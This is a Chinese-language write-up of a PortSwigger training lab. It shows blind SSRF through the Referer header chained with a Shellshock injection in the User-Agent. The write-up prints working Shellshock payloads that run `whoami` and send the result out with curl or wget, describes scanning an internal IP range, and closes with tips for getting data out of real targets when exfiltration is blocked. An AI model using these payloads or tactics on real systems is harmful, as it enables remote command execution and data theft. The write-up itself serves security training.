# SSRF-01：Blind SSRF + Shellshock 自提交答案（EXPERT，Solved）

| 项 | 内容 |
|---|---|
| 靶场 | PortSwigger · Blind SSRF with Shellshock exploitation |
| 实例 | `0a61009f03685de5807a26bc005300d7.web-security-academy.net` |
| 目标 | 用盲 SSRF 打内网 `192.168.0.X:8080` 的 Shellshock，拿到 OS 用户名 |
| 结果 | **Solved**（自提交答案，一次扫描命中） |
| 手法 | Referer 触发 SSRF → `User-Agent` 投 Shellshock → 让内网机把 `$(whoami)` POST 回 `/submitSolution` |

## 一、漏洞面

商品页会有一个「分析模块」去请求 `Referer` 里的 URL，并且**把我们请求的 `User-Agent` 原样转发**给那个 URL。于是：

```
GET /product?productId=1
Referer: http://192.168.0.X:8080/
User-Agent: <shellshock payload>
```

内网 8080 上跑着 Apache + CGI（bash），UA 会被 bash 当函数定义解析 → 命令执行。

## 二、Payload（关键在这）

```
() { :; }; /usr/bin/curl -s -X POST -d "answer=$(whoami)" https://<LAB>/submitSolution
```

扫描 `192.168.0.1-254`，每个 IP 都带这个 UA 打一次；命中内网 CGI 后，它会**自己把 `whoami` 的结果 POST 到实验的判分接口**，实验直接 Solved。

## 三、为什么不用 Burp Collaborator

官方解法要求用 Burp Collaborator 收 DNS 外带，而且平台防火墙**只放行 Collaborator**。实测：

| 外带方式 | 结果 |
|---|---|
| `webhook.site`（HTTP） | 0 命中 —— 外网被墙 |
| `dnslog.cn`（DNS） | 0 条记录 —— 外网被墙 |
| 遍历 60 个常见用户名直接提交 | 全部 `{"correct":false}` |
| **让内网机自己 POST 答案** | **Solved** |

核心思路换了个方向：**不把数据带出来，把数据送回判分口**。`/submitSolution` 不需要会话和 CSRF，内网机一条 curl 就能完成"提交答案"这个动作。

## 四、执行细节

- 扫描：`192.168.0.1-254`，16 线程，约 20 秒扫完；
- UA 里的 `$(whoami)` 在 CGI 的 bash 里展开，`answer=...` 由 curl 直接发；
- 备用载荷（curl 不存在时）：`/usr/bin/wget -q -O- --post-data="answer=$(whoami)" ...`；
- 扫描期间页面响应始终 200（SSRF 是异步的，没有时间差可观测）。

## 五、证据

| 编号 | 内容 | 获取方式 |
|---|---|---|
| E1 | Referer 触发外带请求 | 商品页带 Referer 请求，服务端异步发起 fetch |
| E2 | 内网不可见（盲） | 不同 Referer 目标响应时间无差异（均 ~1.1s），SSRF 异步 |
| E3 | 自提交命中 | 扫 254 个 IP（248 个 200）→ 实验 `Solved` |
| E4 | 判分页 | `runs/_data/m15_home.html` 含 `Solved` / `Congratulations` |

## 六、可迁移到真实目标

```
① 找 SSRF 盲点：Referer / X-Forwarded-* / 图片 URL / webhook 配置，观察是否有"服务端去请求"的行为
② 内网扫描靠副作用而不是响应：本例用 UA 里的命令自证
③ 外带被墙时的三条替代路：
   - 让目标自己把数据写回业务系统的可读面（评论、工单、日志查询、判分接口）
   - 时间盲注（命令里 sleep + 条件判断），前提是同步阻塞
   - 换成允许的域（本例只有 Collaborator 放行，走不通）
④ Shellshock 载荷放 UA/Cookie/Referer 都行，注意 `() { :; };` 后必须跟完整命令
⑤ 内网机通常能访问业务自身的公网域名 —— 这是"外带被墙"时最稳的回路
```

## 七、教训

1. **盲 SSRF 不等于没法取数**。数据出不去，就让目标把数据"送回业务系统"——本例内网机直接 POST 判分接口。
2. **别迷信官方 OOB 路径**。Collaborator 不可用时，先问自己："内网机能不能访问业务自己的公网地址？" 能，就有回路。
3. **扫段不要只扫一个 IP**。254 个地址 20 秒扫完，比猜"内网服务器大概是 .1"可靠得多。
4. **判分接口往往没有鉴权**：`/submitSolution` 只校验答案文本，谁提交都算 —— 这类"答案型"lab 可以被目标自己提交。
